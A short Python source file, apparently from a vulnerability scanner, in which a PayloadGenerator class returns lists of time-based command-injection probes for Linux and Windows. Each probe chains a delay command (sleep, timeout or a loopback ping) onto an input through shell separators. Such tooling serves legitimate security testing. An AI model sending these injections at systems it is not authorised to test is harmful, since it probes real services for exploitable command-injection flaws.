
from typing import List

class PayloadGenerator:
    """Generates payloads for various vulnerability types."""
    
    @staticmethod
    def generate_rce_payloads(os_type: str = "linux") -> List[str]:
        """
        Generate RCE payloads for the specified OS.
        
        Args:
            os_type: "linux" or "windows"
            
        Returns:
            List of payload strings
        """
        payloads = []
        
        if os_type == "linux":
            payloads = [
                "; sleep 5",
                "| sleep 5",
                "& sleep 5",
                "`sleep 5`",
                "$(sleep 5)",
                "; /bin/sleep 5",
                "| /bin/sleep 5",
                "|| sleep 5",
                "&& sleep 5",
                "; sleep 5 #",
                "| sleep 5 #",
                "\n sleep 5 \n",
            ]
        elif os_type == "windows":
            payloads = [
                "& timeout /t 5",
                "| timeout /t 5",
                "&& timeout /t 5",
                "; timeout /t 5",
                "^& timeout /t 5",
                "& ping -n 6 127.0.0.1",
                "| ping -n 6 127.0.0.1",
                "&& ping -n 6 127.0.0.1",
            ]
            
        return payloads
